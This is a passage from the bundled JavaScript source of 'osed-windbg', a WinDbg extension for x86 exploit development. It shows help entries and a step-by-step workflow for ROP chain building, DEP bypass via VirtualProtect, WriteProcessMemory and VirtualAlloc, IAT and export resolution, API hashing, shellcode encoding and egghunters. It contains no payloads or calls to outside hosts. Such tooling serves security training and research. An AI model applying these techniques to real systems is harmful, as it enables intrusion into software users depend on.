      seeAlso: ["rop.corpus.import", "rop.scan_live", "rop.query"]
    },
    {
      name: "rop.pivots",
      description: "Finds, classifies, and ranks stack pivot gadgets from the semantic corpus. Optionally filters by source register or minimum ESP adjustment.",
      usage: "dx @$osed().rop.pivots(register?, minDelta?, verbose?)",
      examples: [
        "dx @$osed().rop.pivots()",
        'dx @$osed().rop.pivots("eax")',
        "dx @$osed().rop.pivots(undefined, 0x100)",
        'dx @$osed().rop.pivots("eax", 0, true)'
      ],
      details: "The default table is compact: Address, Sequence, Type, Stack, Score. Pass true as the third argument for source register, clobbers, and module metadata."
    },
    {
      name: "rop.chain",
      description: "Builds a register-setup chain from the loaded ROP corpus.",
      usage: "dx @$osed().rop.chain(register, value, register2?, value2?, ...)",
      examples: ['dx @$osed().rop.chain("eax", 0xDEADBEEF, "ebx", 0x1000)']
    },
    {
      name: "rop.chain_vp",
      description: "Builds a VirtualProtect PUSHAD chain from the loaded ROP corpus.",
      usage: "dx @$osed().rop.chain_vp(virtualProtect?, retGadget?, returnAddress?, lpAddress?, dwSize?, writable?, flNewProtect?, mode?)",
      examples: ["dx @$osed().rop.chain_vp(0x7C801AD0, 0x62501010, 0x625011AF)"]
    },
    {
      name: "rop.chain_wpm",
      description: "Builds a constrained WriteProcessMemory PUSHAD chain from the loaded ROP corpus.",
      usage: "dx @$osed().rop.chain_wpm(writeProcessMemory?, returnAddress?, lpBuffer?, nSize?, writable?)",
      examples: ["dx @$osed().rop.chain_wpm(0x7C802213, 0x625011AF, 0x0012F800, 0x200)"]
    },
    {
      name: "rop.chain_va",
      description: "Builds a constrained VirtualAlloc PUSHAD chain from the loaded ROP corpus.",
      usage: "dx @$osed().rop.chain_va(virtualAlloc?, returnAddress?, lpAddress?, flAllocationType?, flProtect?)",
      examples: ["dx @$osed().rop.chain_va(0x7C809AE1)"]
    },
    {
      name: "rop.frame_vp",
      description: "Builds a flat VirtualProtect stdcall frame without requiring ROP gadgets.",
      usage: "dx @$osed().rop.frame_vp(virtualProtect?, returnAddress?, lpAddress?, dwSize?, flNewProtect?, writable?, badchars?)",
      examples: ['dx @$osed().rop.frame_vp(0x7C801AD0, 0x625011AF, 0x0012F800, 0x201, 0x40, 0x62506000, "00 0A 0D")']
    },
    {
      name: "rop.frame_wpm",
      description: "Builds a flat WriteProcessMemory stdcall frame without requiring ROP gadgets.",
      usage: "dx @$osed().rop.frame_wpm(writeProcessMemory?, returnAddress?, hProcess?, lpBaseAddress?, lpBuffer?, nSize?, writable?, badchars?)",
      examples: ['dx @$osed().rop.frame_wpm(0x7C802213, 0x625011AF, 0xFFFFFFFF, 0x62502000, 0x0012F800, 0x200, 0x62506000, "00")']
    },
    {
      name: "rop.frame_va",
      description: "Builds a flat VirtualAlloc stdcall frame without requiring ROP gadgets.",
      usage: "dx @$osed().rop.frame_va(virtualAlloc?, returnAddress?, lpAddress?, dwSize?, flAllocationType?, flProtect?, badchars?)",
      examples: ['dx @$osed().rop.frame_va(0x7C809AE1, 0x625011AF, 0, 0x201, 0x1000, 0x40, "00 0A 0D")']
    },
    {
      name: "code_caves",
      description: "Finds contiguous null/int3/nop padding regions in PE sections with exploitation classification, ASLR awareness, and bad-character filtering. Detection heuristics inspired by nop-tech/codecaver (https://github.com/nop-tech/codecaver).",
      usage: "dx @$osed().code_caves(module?, minSize?, maxResults?, badChars?, capability?)",
      examples: [
        "dx @$osed().code_caves()",
        'dx @$osed().code_caves("essfunc")',
        'dx @$osed().code_caves("essfunc", 100)',
        'dx @$osed().code_caves("essfunc", 50, 25, "00 0A 0D")',
        'dx @$osed().code_caves("", 50, 25, "", "EXEC")'
      ]
    },
    {
      name: "sc.iat",
      description: "Enumerates imported addresses for a module, optionally filtered by DLL or symbol substring.",
      usage: "dx @$osed().sc.iat(module?, filter?)",
      examples: ["dx @$osed().sc.iat()", 'dx @$osed().sc.iat("app.exe", "Virtual")']
    },
    {
      name: "sc.iat_find",
      description: "Searches all loaded modules for matching IAT entries.",
      usage: "dx @$osed().sc.iat_find(symbol)",
      examples: ['dx @$osed().sc.iat_find("VirtualAlloc")']
    },
    {
      name: "sc.iat_ptr",
      description: "Resolves one imported symbol to its IAT slot and current target pointer.",
      usage: "dx @$osed().sc.iat_ptr(module, symbol)",
      examples: ['dx @$osed().sc.iat_ptr("app.exe", "VirtualProtect")']
    },
    {
      name: "sc.exportdir",
      description: "Shows PE export directory addresses and table metadata.",
      usage: "dx @$osed().sc.exportdir(module)",
      examples: ['dx @$osed().sc.exportdir("kernel32")']
    },
    {
      name: "sc.export",
      description: "Resolves an export by name and reports ordinal, RVA, VA, and forwarder data.",
      usage: "dx @$osed().sc.export(module, symbol)",
      examples: ['dx @$osed().sc.export("kernel32", "GetProcAddress")']
    },
    {
      name: "sc.exportwalk",
      description: "Walks PE export resolution checkpoints.",
      usage: "dx @$osed().sc.exportwalk(module, symbol?, verbose?)",
      examples: ['dx @$osed().sc.exportwalk("kernel32", "GetProcAddress")']
    },
    {
      name: "sc.exportat",
      description: "Resolves an export by ordinal index.",
      usage: "dx @$osed().sc.exportat(module, ordinalIndex)",
      examples: ['dx @$osed().sc.exportat("kernel32", 842)']
    },
    {
      name: "sc.hashresolve",
      description: "Resolves an API hash against module exports.",
      usage: "dx @$osed().sc.hashresolve(module, hashValue, algorithm?)",
      examples: ['dx @$osed().sc.hashresolve("kernel32", 0x7c0dfcaa, "ROR13")']
    },
    {
      name: "sc.exports",
      description: "Enumerates exported symbols, optionally filtered by substring.",
      usage: "dx @$osed().sc.exports(module, filter?)",
      examples: ['dx @$osed().sc.exports("kernel32", "Virtual")']
    },
    {
      name: "sc.resolve",
      description: "Resolves one export to an address.",
      usage: "dx @$osed().sc.resolve(module, symbol)",
      examples: ['dx @$osed().sc.resolve("kernel32", "WinExec")']
    },
    {
      name: "sc.hashes",
      description: "Hashes named exports with the selected shellforge-compatible algorithm.",
      usage: "dx @$osed().sc.hashes(module, algorithm?)",
      examples: ['dx @$osed().sc.hashes("kernel32", "crc32")']
    },
    {
      name: "sc.hash",
      description: "Hashes one API name.",
      usage: "dx @$osed().sc.hash(name, algorithm?)",
      examples: ['dx @$osed().sc.hash("WinExec", "ROR13")']
    },
    {
      name: "sc.algorithms",
      description: "Lists supported API hash algorithms.",
      usage: "dx @$osed().sc.algorithms()",
      examples: ["dx @$osed().sc.algorithms()"]
    },
    {
      name: "sc.pe",
      description: "Prints PE header fields for a module.",
      usage: "dx @$osed().sc.pe(module)",
      examples: ['dx @$osed().sc.pe("kernel32")']
    },
    {
      name: "sc.base",
      description: "Resolves a module base address.",
      usage: "dx @$osed().sc.base(module)",
      examples: ['dx @$osed().sc.base("kernel32")']
    },
    {
      name: "sc.modules",
      description: "Lists loaded modules.",
      usage: "dx @$osed().sc.modules()",
      examples: ["dx @$osed().sc.modules()"]
    },
    {
      name: "sc.peb",
      description: "Dumps current PEB-oriented module evidence.",
      usage: "dx @$osed().sc.peb()",
      examples: ["dx @$osed().sc.peb()"]
    },
    {
      name: "sc.module_pages",
      description: "Reports module size and estimated page count.",
      usage: "dx @$osed().sc.module_pages(module)",
      examples: ['dx @$osed().sc.module_pages("kernel32")']
    },
    {
      name: "sc.page_summary",
      description: "Buckets module pages by protection value.",
      usage: "dx @$osed().sc.page_summary(module)",
      examples: ['dx @$osed().sc.page_summary("kernel32")']
    },
    {
      name: "stackmap",
      description: "Maps the call stack at crash time, separating pattern provenance (PATTERN), explicit control evidence (CONTROLLED_DATA), and repeated-byte inference (LIKELY_CONTROLLED_DATA). Chain entry remains pattern-specific.",
      usage: "dx @$osed().stackmap(depth?, patternLength?)",
      examples: [
        "dx @$osed().stackmap()",
        "dx @$osed().stackmap(128)",
        "dx @$osed().stackmap(64, 20000)"
      ]
    },
    {
      name: "exploit.state",
      description: "Views or updates the cached exploit state used by rop.synthesize(). Populated automatically by triage(); individual fields can be set or overridden manually.",
      usage: "dx @$osed().exploit.state(overrides?)",
      examples: [
        "dx @$osed().exploit.state()"
      ]
    },
    {
      name: "exploit.clear",
      description: "Clears the cached exploit state.",
      usage: "dx @$osed().exploit.clear()",
      examples: ["dx @$osed().exploit.clear()"]
    },
    {
      name: "rop.gadget_info",
      description: "Full semantic breakdown of a single gadget by address, or inspect a chain step by index. Shows instruction sequence, all capabilities, side effects (clobbers, fillers, safety), stack delta, retN, register transforms, memory reads/writes, badchar safety, and all corpus locations. For value/filler steps, shows the slot kind, hex value, role, and badchar safety.",
      usage: "dx @$osed().rop.gadget_info(address | {step: N})",
      examples: [
        "dx @$osed().rop.gadget_info(0x10154112)",
        "dx @$osed().rop.gadget_info(0x625011AF)",
        "dx @$osed().rop.gadget_info({step: 3})"
      ],
      details: "Deep-dives a single gadget from the active corpus. Unlike corpus.lookup (which gives a quick summary), gadget_info exposes every semantic property the pipeline knows about the gadget, including the full side-effect model from value_solver \u2014 the same analysis rop.generate uses when deciding whether a gadget is safe to include in a chain. With {step: N}, inspects the Nth step in the last generated chain: for gadget steps it recurses into the full breakdown; for value/filler/placeholder steps it reports the slot kind, hex value, comment, and badchar safety.",
      seeAlso: ["rop.corpus.lookup", "rop.query", "rop.equiv", "rop.memory_plan"]
    },
    {
      name: "rop.chain_edit",
      description: "Swaps a gadget at a specific step index in the last generated or edited chain and re-emits the Python. Supports iterative editing \u2014 run chain_edit repeatedly to refine a chain without re-running the full pipeline. Shows a before/after diff, checks badchar safety, and warns about side effects.",
      usage: "dx @$osed().rop.chain_edit(stepIndex, newGadgetAddress)",
      examples: [
        "dx @$osed().rop.chain_edit(0, 0x625011AF)",
        "dx @$osed().rop.chain_edit({step: 2, address: 0x10154112})"
      ],
      details: "Edits the chain in place: replaces the gadget at the given step index with a new address, looks up the new gadget in the corpus for its instruction label, and re-emits the full Python chain. Accepts the result of both rop.generate and previous rop.chain_edit calls, so you can edit iteratively. Shows an OldSequence/NewSequence diff of the replaced step, checks whether the new address is badchar-safe, and warns about clobbers via gadgetEffects. Only gadget steps can be edited \u2014 value/filler slots cannot. The step index is zero-based.",
      seeAlso: ["rop.generate", "rop.build", "rop.gadget_info", "rop.memory_plan"]
    },
    {
      name: "sc.iat_scan",
      description: "Bulk IAT dump across all loaded modules. Shows every IAT entry with its slot address and whether that slot address is badchar-safe. Use to find usable IAT slots for DEP bypass chains.",
      usage: "dx @$osed().sc.iat_scan(badchars?)",
      examples: [
        "dx @$osed().sc.iat_scan()",
        'dx @$osed().sc.iat_scan("00 0a 0d")'
      ],
      details: "Enumerates the Import Address Table of every loaded module and reports each entry's slot address, target, and badchar safety. Without badchars, all slots show as safe. This is the bulk version of sc.iat (single module) and sc.iat_find (symbol search) \u2014 it gives you the full picture across the process.",
      seeAlso: ["sc.iat", "sc.iat_find", "sc.iat_ptr"]
    },
    {
      name: "rop.memory_plan",
      description: "Visualizes the full stack layout of the last generated chain. Shows each DWORD with its byte offset, hex value, role (gadget/value/filler/retN pad/placeholder), badchar safety, and semantic comment. Use to debug chains that crash or verify the layout before proving.",
      usage: "dx @$osed().rop.memory_plan(baseOffset?)",
      examples: [
        "dx @$osed().rop.memory_plan()",
        "dx @$osed().rop.memory_plan(0x218)"
      ],
      details: "Reads the chain from the last rop.generate or rop.chain_edit result. The optional base offset shifts all displayed offsets \u2014 set it to your EIP-to-chain distance so offsets match your exploit buffer layout. Badchar status is checked against the active corpus badchar set.",
      seeAlso: ["rop.generate", "rop.verify", "rop.chain_edit", "rop.gadget_info"]
    }
  ];
  function findHelpEntry(name) {
    const normalized = name.trim().toLowerCase();
    return NAMESPACE_HELP_ENTRIES.find((entry) => entry.name.toLowerCase() === normalized);
  }
  function helpRows(entry) {
    return [
      {
        Helper: entry.name,
        Usage: entry.usage,
        Description: entry.description
      },
      ...normalizeHelpExamples(entry.examples).map((example) => ({
        Helper: "example",
        Usage: example.command,
        Description: ""
      })),
      ...entry.seeAlso && entry.seeAlso.length > 0 ? [{ Helper: "see also", Usage: entry.seeAlso.join(", "), Description: "" }] : []
    ];
  }

  // src/core/version.ts
  function readBuildString(key2, fallback) {
    let value;
    switch (key2) {
      case "__OSED_VERSION__":
        value = true ? "1.0.4" : globalThis[key2];
        break;
      case "__OSED_BUILD_TIME__":
        value = true ? "2026-12-31T23:24:53.018Z" : globalThis[key2];
        break;
      case "__OSED_GIT_COMMIT__":
        value = true ? "57a689f608a4" : globalThis[key2];
        break;
    }
    return typeof value === "string" && value.length > 0 ? value : fallback;
  }
  function readBuildBoolean(key2, fallback) {
    const value = true ? false : globalThis[key2];
    return typeof value === "boolean" ? value : fallback;
  }
  function getVersionInfo() {
    return {
      name: "osed-windbg",
      version: readBuildString("__OSED_VERSION__", "dev"),
      buildTime: readBuildString("__OSED_BUILD_TIME__", "unknown"),
      gitCommit: readBuildString("__OSED_GIT_COMMIT__", "unknown"),
      gitDirty: readBuildBoolean("__OSED_GIT_DIRTY__", false)
    };
  }

  // src/core/help_render.ts
  var HELP_WIDTH = 68;
  var INDEX_NAME_WIDTH = 24;
  var DETAIL_NAME_WIDTH = 23;
  var ROOT_CATEGORY_ORDER = ["crash", "target", "payload", "rop", "seh", "shellcode", "pe-api", "strings", "format", "tools"];
  var ROP_TASK_ORDER = ["discovery", "analysis", "planning", "construction", "editing", "control flow", "validation", "persistence", "export"];
  var CATEGORY_LABELS = {
    "pe-api": "PE / API"
  };
  function words(text) {
    return text.trim().split(/\s+/).filter(Boolean);
  }
  function wrapText(text, width = HELP_WIDTH, indent = "") {
    const available = Math.max(1, width - indent.length);
    const lines = [];
    let line = "";
    for (const word of words(text)) {
      if (!line) {
        line = word;
      } else if (line.length + 1 + word.length <= available) {
        line += ` ${word}`;
      } else {
        lines.push(`${indent}${line}`);
        line = word;
      }
    }
    if (line) lines.push(`${indent}${line}`);
    return lines.length > 0 ? lines : [indent];
  }
  function ruler() {
    return "\u2500".repeat(HELP_WIDTH);
  }
  function labelled(label, value) {
    return wrapText(value, HELP_WIDTH, " ".repeat(label.length)).map((line, index) => index === 0 ? `${label}${line.trimStart()}` : line);
  }
  function exampleLines(examples) {
    return normalizeHelpExamples(examples).flatMap((example) => {
      const [command2, note] = example.command.split(/\s+\/\/\s+/, 2);
      return [
        ...example.label ? wrapText(`${example.label}:`, HELP_WIDTH, "  ") : [],
        `  ${command2}`,
        ...note ? wrapText(note, HELP_WIDTH, "  ") : []
      ];
    });
  }
  function orderedGroups(groups, order = ROOT_CATEGORY_ORDER) {
    const rank = (name) => {
      const found = order.indexOf(name);
      return found === -1 ? order.length : found;
    };
    return [...groups.entries()].sort(([a], [b]) => rank(a) - rank(b) || a.localeCompare(b));
  }
  function categoryLabel(key2) {
    var _a;
    return (_a = CATEGORY_LABELS[key2]) != null ? _a : key2.toUpperCase();
  }
  function renderListing(entries) {
    return entries.map((entry) => {
      var _a;
      const label = `  ${entry.name}(...)`;
      const summary = (_a = entry.summary) != null ? _a : entry.description;
      if (label.length >= INDEX_NAME_WIDTH) {
        return `${label}  ${summary}`;
      }
      return `${label.padEnd(INDEX_NAME_WIDTH)}${summary}`;
    });
  }
  function renderDetailListing(entries) {
    const nameWidth = Math.max(DETAIL_NAME_WIDTH, ...entries.map((e) => e.name.length + 2));
    return entries.flatMap((entry) => {
      var _a;
      const summary = (_a = entry.summary) != null ? _a : entry.description;
      if (entry.name.length + 2 > nameWidth) {
        return [entry.name, ...wrapText(summary, HELP_WIDTH, "  ")];
      }
      const descWidth = HELP_WIDTH - nameWidth;
      const wrapped = wrapText(summary, descWidth);
      return wrapped.map((line, i) => `${i === 0 ? entry.name.padEnd(nameWidth) : " ".repeat(nameWidth)}${line}`);
    });
  }
  function renderOverview(groups) {
    const info2 = getVersionInfo();
    const banner = `OSED-WINDBG ${info2.version}`;
    const lines = [
      "",
      `\u256D\u2500 ${banner} ${"\u2500".repeat(Math.max(0, HELP_WIDTH - banner.length - 4))}\u256E`,
      `\u2502 Exploit development \xB7 x86 \xB7 WinDbg JavaScript extension${" ".repeat(Math.max(0, HELP_WIDTH - 57))}\u2502`,
      `\u2570${"\u2500".repeat(HELP_WIDTH - 1)}\u256F`
    ];
    lines.push(
      "",
      "QUICK START",
      `  ${"triage()".padEnd(INDEX_NAME_WIDTH - 2)}Analyze current crash and exploitability`,
      `  ${'help("workflow")'.padEnd(INDEX_NAME_WIDTH - 2)}Step-by-step exploit pipeline guide`,
      `  ${'help("rop")'.padEnd(INDEX_NAME_WIDTH - 2)}ROP discovery, planning, and construction`,
      `  ${'help("all")'.padEnd(INDEX_NAME_WIDTH - 2)}Complete command reference`,
      `  ${'help("?pivot")'.padEnd(INDEX_NAME_WIDTH - 2)}Search commands by keyword`
    );
    for (const [category, entries] of orderedGroups(groups)) {
      lines.push("", categoryLabel(category));
      lines.push(...renderListing(entries));
    }
    lines.push(
      "",
      ruler(),
      `  ${'help("<command>")'.padEnd(INDEX_NAME_WIDTH - 2)}Command details`,
      `  ${'help("<category>")'.padEnd(INDEX_NAME_WIDTH - 2)}Category reference`,
      `  ${'help("?term")'.padEnd(INDEX_NAME_WIDTH - 2)}Search commands`
    );
    return lines;
  }
  function renderAll(groups) {
    const lines = ["", `=== All OSED Commands ===`];
    for (const [category, entries] of orderedGroups(groups)) {
      lines.push("", categoryLabel(category));
      lines.push(...renderDetailListing(entries));
    }
    return lines;
  }
  function renderNamespace(name, groups) {
    var _a;
    const label = categoryLabel(name.toLowerCase());
    const lines = ["", `${label} \u2014 COMMAND REFERENCE`, ruler()];
    for (const [task, entries] of orderedGroups(groups, name.toLowerCase() === "rop" ? ROP_TASK_ORDER : [])) {
      lines.push("", task.toUpperCase());
      for (const entry of entries) {
        const summary = (_a = entry.summary) != null ? _a : entry.description;
        lines.push(`  ${entry.usage.replace(/^dx @\$osed\(\)\./, "")}`);
        lines.push(...wrapText(summary, HELP_WIDTH, "      "));
        lines.push("");
      }
    }
    lines.push(
      ruler(),
      `  help("<command>")  Command details    help("?term")  Search`
    );
    return lines;
  }
  function renderSearch(query, groups, total) {
    const lines = ["", `=== Search: ${query} (${total} ${total === 1 ? "match" : "matches"}) ===`];
    if (total === 0) return [...lines, "No matching commands."];
    for (const [category, entries] of orderedGroups(groups)) {
      lines.push("", categoryLabel(category));
      lines.push(...renderListing(entries));
    }
    return lines;
  }
  function renderCandidates(suffix, entries) {
    const lines = ["", `=== Ambiguous help: ${suffix} ===`];
    lines.push("Multiple commands match this suffix:", ...renderListing(entries));
    return lines;
  }
  function renderCompactDetail(entry) {
    var _a, _b, _c;
    const examples = normalizeHelpExamples(entry.examples);
    const lines = ["", `=== Help: ${entry.name} ===`];
    lines.push(...wrapText((_a = entry.summary) != null ? _a : entry.description, HELP_WIDTH));
    if (examples[0]) {
      const [command2, note] = examples[0].command.split(/\s+\/\/\s+/, 2);
      lines.push("", "RUN", `  ${command2}`, ...note ? wrapText(note, HELP_WIDTH, "  ") : []);
    }
    if ((_b = entry.prerequisites) == null ? void 0 : _b.length) lines.push("", "REQUIRES", ...entry.prerequisites.flatMap((value) => wrapText(value, HELP_WIDTH, "  ")));
    if ((_c = entry.seeAlso) == null ? void 0 : _c.length) lines.push("", "NEXT", ...wrapText(entry.seeAlso.join(", "), HELP_WIDTH, "  "));
    lines.push("", `MORE \u2192 help("${entry.name}", "full")`);
    return lines;
  }
  function renderWorkflow() {
    const lines = [
      "",
      "\u256D\u2500 OSED EXPLOIT DEVELOPMENT WORKFLOW \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u256E",
      "\u2502 Step-by-step pipeline from crash to working exploit.        \u2502",
      "\u2570\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u256F",
      "",
      "1. CRASH ANALYSIS",
      "   triage()             Classify crash, check mitigations",
      "   findmsp()            Find cyclic offsets in registers",
      "   stackmap()           Map controlled stack regions",
      "   landing()            Analyze execution landing protections",
      "",
      "   \u2192 You now know: EIP offset, controlled registers, DEP/ASLR",
      "",
      "2. TARGET RECONNAISSANCE",
      "   modules()            List modules and mitigations",
      "   sc.iat_scan(bc?)     Bulk IAT dump, badchar-safe slots",
      "   sc.iat_find(sym)     Find specific API across all modules",
      "   memory(addr)         Check region protections",
      "   code_caves(mod)      Find staging regions",
      "",
      "   \u2192 You now know: which modules are ASLR-free, usable IAT",
      "",
      "3. BAD CHARACTER IDENTIFICATION",
      "   badchar_array()      Generate test array",
      "   badchars(addr)       Compare sent vs. received bytes",
      "   badchar_find(addr)   Locate array in memory",
      "",
      "   \u2192 You now have: a confirmed badchar set",
      "",
      "4. ROP CORPUS BUILDING",
      "   rop.scan_live(mods, {badchars})   Discover gadgets",
      "   rop.corpus.validate()             Verify byte integrity",
      "   rop.corpus.export(path)           Save for reuse",
      "   rop.corpus.rescan()               Re-scan after relaunch",
      "",
      "   \u2192 You now have: a semantic gadget corpus",
      "",
      "5. GADGET ANALYSIS",
      "   rop.query({...})     Search by capability / register",
      "   rop.capabilities()   Summarize available primitives",
      "   rop.gadget_info(addr) Deep-dive a single gadget",
      "   rop.equiv(reg, val)  All recipes to load a value",
      "   rop.pivots()         Find stack pivot candidates",
      "",
      "   \u2192 You understand: what your corpus can and cannot do",
      "",
      "6. CHAIN GENERATION",
      "   rop.generate({api, ...})   Auto-build an API-call chain",
      "   rop.chain_edit(step, addr) Hot-patch a gadget in the chain",
      "   rop.memory_plan()          Visualize the chain stack layout",
      "   rop.build({api, path})     Generate + save Python exploit",
      "",
      "   Alternative (manual):",
      "   rop.plan()           Compare strategies",
      "   rop.emit(planId)     Select gadgets for a strategy",
      "   rop.synthesize()     Build the concrete stack layout",
      "   rop.construct(...)   Build register-load recipes",
      "   rop.setup(...)       Stage registers for a call frame",
      "",
      "   \u2192 You now have: a ROP chain (auto or manual)",
      "",
      "7. VERIFICATION",
      "   rop.verify()         Check chain structure and side effects",
      "   rop.prove()          Trace execution in WinDbg",
      "",
      "   \u2192 Chain is validated against live memory",
      "",
      "8. PAYLOAD ASSEMBLY",
      "   rop.build({..., path})  Save exploit Python to file",
      "   rop.export(planId, path) Export a manual chain",
      "   encode(sc, {badchars})   Encode shellcode",
      "   egghunter(tag)           Generate egghunter stub",
      "",
      ruler(),
      '  help("rop")           Full ROP command reference',
      '  help("<command>")     Detailed help for any command',
      '  help("?term")         Search by keyword'
    ];
    return lines;
  }
  function renderFullDetail(entry) {
    var _a, _b, _c, _d;
    const lines = ["", `=== Help: ${entry.name} ===`];
    lines.push("PURPOSE", ...wrapText(entry.description, HELP_WIDTH, "  "), "", "USAGE", `  ${entry.usage}`);
    if (entry.details) lines.push("", "DETAILS", ...wrapText(entry.details, HELP_WIDTH, "  "));
    if ((_a = entry.arguments) == null ? void 0 : _a.length) lines.push("", "ARGUMENTS", ...entry.arguments.flatMap((argument) => labelled(`  ${argument.name}${argument.required ? "" : "?"}: `, argument.description)));
    if ((_b = entry.prerequisites) == null ? void 0 : _b.length) lines.push("", "REQUIRES", ...entry.prerequisites.flatMap((value) => wrapText(value, HELP_WIDTH, "  ")));
    if ((_c = entry.limitations) == null ? void 0 : _c.length) lines.push("", "LIMITATIONS", ...entry.limitations.flatMap((value) => wrapText(value, HELP_WIDTH, "  ")));
    if (entry.examples.length) lines.push("", "EXAMPLES", ...exampleLines(entry.examples));
    if ((_d = entry.seeAlso) == null ? void 0 : _d.length) lines.push("", "SEE ALSO", ...wrapText(entry.seeAlso.join(", "), HELP_WIDTH, "  "));
    return lines;
  }

  // src/commands/help.ts
  var categoryForName = (name) => {
    if (name.startsWith("rop") || name === "retn" || name === "add_esp" || name === "pivots") return "rop";
    if (name === "seh" || name === "seh_ppr" || name.startsWith("seh.")) return "seh";
    if (name.startsWith("sc.")) return "pe-api";
    if (name.startsWith("str.")) return "strings";
    if (name.startsWith("fmt.") || name === "fmt_build" || name === "fmt_offset") return "format";
    if (name.startsWith("pattern") || ["badchars", "badchar_array", "badchar_find"].includes(name)) return "payload";
    if (["triage", "landing", "stackmap", "findmsp"].includes(name)) return "crash";
    if (["modules", "memory", "code_caves", "find_mem_bytes", "find_ptr", "find_stack_bytes", "find_bytes"].includes(name)) return "target";
    if (["egghunter", "encode", "nop"].includes(name)) return "shellcode";
    return "tools";
  };
  var LISTING_SUMMARIES = {
    triage: "Crash and mitigation summary",
    findmsp: "Find cyclic offsets in registers and memory",
    landing: "Analyze execution landing and protections",
    stackmap: "Identify controlled stack regions",
    modules: "Modules, bases, and mitigations",
    memory: "Inspect memory region and protections",
    code_caves: "Find candidate staging regions",
    pattern_create: "Generate a cyclic pattern",
    pattern_offset: "Resolve a cyclic offset",
    badchars: "Compare candidate bytes with memory",
    badchar_array: "Generate a bad-character test array",
    badchar_find: "Locate a sent bad-character array in memory",
    find_bytes: "Find byte sequence in PE sections",
    find_mem_bytes: "Find byte sequence in a memory range",
    find_stack_bytes: "Find byte sequence on the stack",
    find_ptr: "Search executable memory for instruction bytes",
    "rop.scan": "Load gadgets into the semantic corpus",
    "rop.scan_live": "Discover gadgets in loaded modules",
    "rop.api_plan": "Discover validated API address-resolution candidates",
    "rop.api_build": "Construct a bounded API-address resolution chain",
    "rop.query": "Search gadgets by capability or instruction",
    "rop.capabilities": "Summarize available ROP primitives",
    "rop.plan": "Compare API-call construction strategies",
    "rop.emit": "Select gadgets for a strategy",
    "rop.synthesize": "Build a concrete stack layout",
    "rop.construct": "Build register-load ROP recipes",
    "rop.setup": "Stage registers for a call frame",
    "rop.frame_write": "Construct stdcall frames in memory",
    "rop.slot_call": "Call APIs through stable IAT slots",
    "rop.generate": "Generate an API-call chain",
    "rop.verify": "Verify chain structure and side effects",
    "rop.prove": "Trace chain execution in WinDbg",
    "rop.pivots": "Find and rank stack pivot gadgets",
    "rop.corpus.export": "Save the semantic corpus to disk",
    "rop.corpus.import": "Load a corpus as inactive evidence",
    "rop.corpus.validate": "Validate corpus against live memory",
    "rop.corpus.report": "Print a human-readable gadget inventory",
    "rop.frame_va": "Build a VirtualAlloc stdcall frame",
    "rop.frame_vp": "Build a VirtualProtect stdcall frame",
    "rop.frame_wpm": "Build a WriteProcessMemory stdcall frame",
    "rop.chain": "Build a register-setup chain",
    "rop.chain_va": "Build a VirtualAlloc PUSHAD chain",
    "rop.chain_vp": "Build a VirtualProtect PUSHAD chain",
    "rop.chain_wpm": "Build a WriteProcessMemory PUSHAD chain",
    "rop.export": "Export gadgets and chain as Python",
    "rop.find": "Legacy ROP helper and module triage",
    rop_find: "Flat alias for legacy ROP helper triage",
    rop_suggest: "Suggest exploit-friendly gadget patterns",
    rop_template: "Print a commented ROP chain skeleton",
    pivots: "Scan for stack pivot candidates",
    retn: "Scan for retn N gadgets",
    add_esp: "Scan for add esp, N gadgets",
    seh: "Walk current thread SEH chain",
    seh_ppr: "Find POP-POP-RET candidates",
    "seh.visualize": "Inspect the exception-handler chain",
    encode: "Encode shellcode around forbidden bytes",
    egghunter: "Generate an egghunter stub",
    nop: "Generate a NOP sled",
    "sc.iat": "Inspect imported APIs and IAT entries",
    "sc.iat_find": "Search all modules for matching IAT entries",
    "sc.iat_ptr": "Resolve an import to its IAT slot",
    "sc.resolve": "Resolve API exports",
    "sc.export": "Resolve an export by name",
    "sc.exportat": "Resolve an export by ordinal",
    "sc.exportdir": "Show PE export directory metadata",
    "sc.exportwalk": "Walk PE export resolution checkpoints",
    "sc.exports": "Enumerate exported symbols",
    "sc.hash": "Hash one API name",
    "sc.hashes": "Hash named exports with a given algorithm",
    "sc.hashresolve": "Resolve an API hash against exports",
    "sc.algorithms": "List supported API hash algorithms",
    "sc.pe": "Print PE header fields",
    "sc.base": "Resolve a module base address",
    "sc.modules": "List loaded modules",
    "sc.peb": "Dump PEB-oriented module evidence",
    "sc.module_pages": "Report module size and page count",
    "sc.page_summary": "Bucket module pages by protection",
    "str.find": "Search process memory for strings",
    "str.read": "Read a string from memory",
    "str.refs": "Find executable pointers to a string",
    "str.bytes": "Encode text as payload bytes",
    "leak.classify": "Classify a pointer without dereferencing",
    "leak.scan": "Scan bounded memory for pointer candidates",
    "leak.analyze": "Analyze supplied output for pointer candidates",
    "leak.base": "Calculate and validate a module base",
    "pattern.create": "Generate cyclic pattern text",
    "pattern.offset": "Find an offset in a pattern family",
    fmt_build: "Construct format-string payload components",
    fmt_offset: "Find the controlled parameter index",
    fmt_inspect: "Inspect a paused printf-family format argument",
    "fmt.build": "Construct format-string payload components",
    "fmt.offset": "Find the controlled parameter index",
    "fmt.inspect": "Inspect a paused printf-family format argument",
    exploit: "Emit exploit-development command workflows",
    "exploit.state": "View or update cached exploit state",
    "exploit.clear": "Clear the cached exploit state",
    "rop.build": "Generate and optionally save exploit Python",
    "rop.equiv": "Show all value-construction recipes for a register",
    "rop.gadget_info": "Full semantic breakdown of a single gadget",
    "rop.chain_edit": "Hot-patch a gadget in the last generated chain",
    "rop.corpus.rescan": "Re-scan modules to pick up new bases",
    "rop.memory_plan": "Visualize the chain stack layout",
    "sc.iat_scan": "Bulk IAT dump with badchar safety per slot",
    math: "Format an integer as hex, signed, unsigned, LE",
    leak_classify: "Classify a pointer without dereferencing",
    leak_scan: "Scan bounded memory for pointer candidates",
    leak_analyze: "Analyze supplied output for pointer candidates",
    leak_base: "Calculate and validate a module base",
    help: "List commands or show detailed help",
    reload: "Clear and re-register command registry",
